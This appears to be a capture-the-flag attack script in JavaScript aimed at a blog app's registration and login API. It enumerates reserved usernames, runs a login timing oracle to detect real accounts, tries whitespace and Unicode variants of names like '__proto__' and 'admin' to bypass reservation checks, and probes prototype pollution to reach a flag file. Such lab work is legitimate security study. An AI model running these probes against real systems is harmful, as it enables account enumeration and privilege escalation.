import { req } from './cli.mjs';

const B = 'blog-assets-1250000000';
const J = b => ({ method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(b) });
const code = t => (t.match(/<Code>([^<]+)<\/Code>/) || [, 'TEXT'])[1];

// ---- 1. reserved-name matrix ----
const names = [
  'admin', 'administrator', 'root', 'Admin', 'ADMIN', 'root1', 'admin1',
  '__proto__', 'constructor', 'prototype', 'toString', 'valueOf', 'hasOwnProperty',
  '__defineGetter__', '__defineSetter__', '__lookupGetter__', '__lookupSetter__',
  'isPrototypeOf', 'propertyIsEnumerable', 'toLocaleString',
  'then', 'length', 'name', 'call', 'apply', 'bind', 'arguments', 'caller',
  'watch', 'unwatch', 'eval', 'this', 'window', 'global', 'globalThis', 'process',
  'Object', 'Function', 'Array', 'String', 'Number', 'Boolean', 'Symbol', 'JSON',
  'console', 'require', 'module', 'exports', 'fs', 'path', 'os', 'Buffer',
  'null', 'undefined', 'true', 'false', 'NaN', 'Infinity',
  'site_admin', 'siteadmin', 'blog_owner', 'owner', 'webmaster', 'master',
  'isctf', 'ISCTF', 'coinsheep', 'admin_admin', 'the_site_admin',
];

console.log('=== register matrix ===');
const reserved = [];
for (const n of names) {
  const r = await req('/api/register', J({ username: n, password: 'Zz9!' + n.slice(0, 6) }));
  const tag = r.status === 409 ? '409-RESERVED' : r.status === 200 ? '200-new' : `${r.status}`;
  if (r.status === 409) reserved.push(n);
  console.log(`  ${String(r.status).padEnd(4)} ${n.padEnd(22)} ${tag}  ${r.text.replace(/\s+/g, ' ').slice(0, 45)}`);
}

// ---- 2. timing oracle: real user (bcrypt) vs prototype truthiness ----
async function timeLogin(u, p, n = 4) {
  const t = [];
  for (let i = 0; i < n; i++) {
    const s = performance.now();
    await req('/api/login', J({ username: u, password: p }));
    t.push(performance.now() - s);
  }
  t.sort((a, b) => a - b);
  return t.slice(1, -1).reduce((a, b) => a + b, 0) / (t.length - 2);
}
console.log('\n=== login timing (median, ms) ===');
const base = { 'nonexistent_zzz': await timeLogin('nonexistent_zzz', 'x') };
console.log(`  ${'nonexistent_zzz'.padEnd(22)} ${base.nonexistent_zzz.toFixed(1)}`);
for (const n of ['admin', 'administrator', 'root', ...reserved.filter(x => !['admin', 'administrator', 'root'].includes(x)).slice(0, 10)]) {
  const ms = await timeLogin(n, 'definitely_wrong_pw_123');
  console.log(`  ${n.padEnd(22)} ${ms.toFixed(1)}`);
}

// ---- 3. trim-variant attacks on reserved names ----
console.log('\n=== reserved-name trim variants ===');
const variants = ['__proto__ ', '__proto__\t', '__proto__\r', '__proto__\n', '__proto__\u0000', '__proto__\u200b', '__proto__\u00a0',
  'constructor ', 'toString ', 'prototype ', 'valueOf ', 'hasOwnProperty ', '__defineGetter__ ',
  'admin\t', 'admin\u00a0', ' admin', '\tadmin'];
for (const v of variants) {
  const r = await req('/api/register', J({ username: v, password: 'Zz9!pass' }));
  console.log(`  ${String(r.status).padEnd(4)} ${JSON.stringify(v).padEnd(26)} ${r.text.replace(/\s+/g, ' ').slice(0, 40)}`);
}

// ---- 4. if anything registered, check role + /cos ----
console.log('\n=== pollution probes via odd names ===');
for (const v of ['__proto__.', 'constructor.prototype', '__proto__x', 'constructorx']) {
  const r = await req('/api/register', J({ username: v, password: 'Zz9!pass' }));
  console.log(`  reg ${JSON.stringify(v)} -> ${r.status} ${r.text.replace(/\s+/g, ' ').slice(0, 40)}`);
  if (r.status === 200) {
    const sid = (r.headers?.['set-cookie'] || '').match(/sid=([0-9a-f]+)/)?.[1];
    const me = await req('/api/me', { sid });
    const cos = await req(`/cos/${B}/flag-part2.txt`, { sid });
    console.log(`     me=${me.text.replace(/\s+/g, ' ')} cos=${cos.status} ${code(cos.text)}`);
  }
}
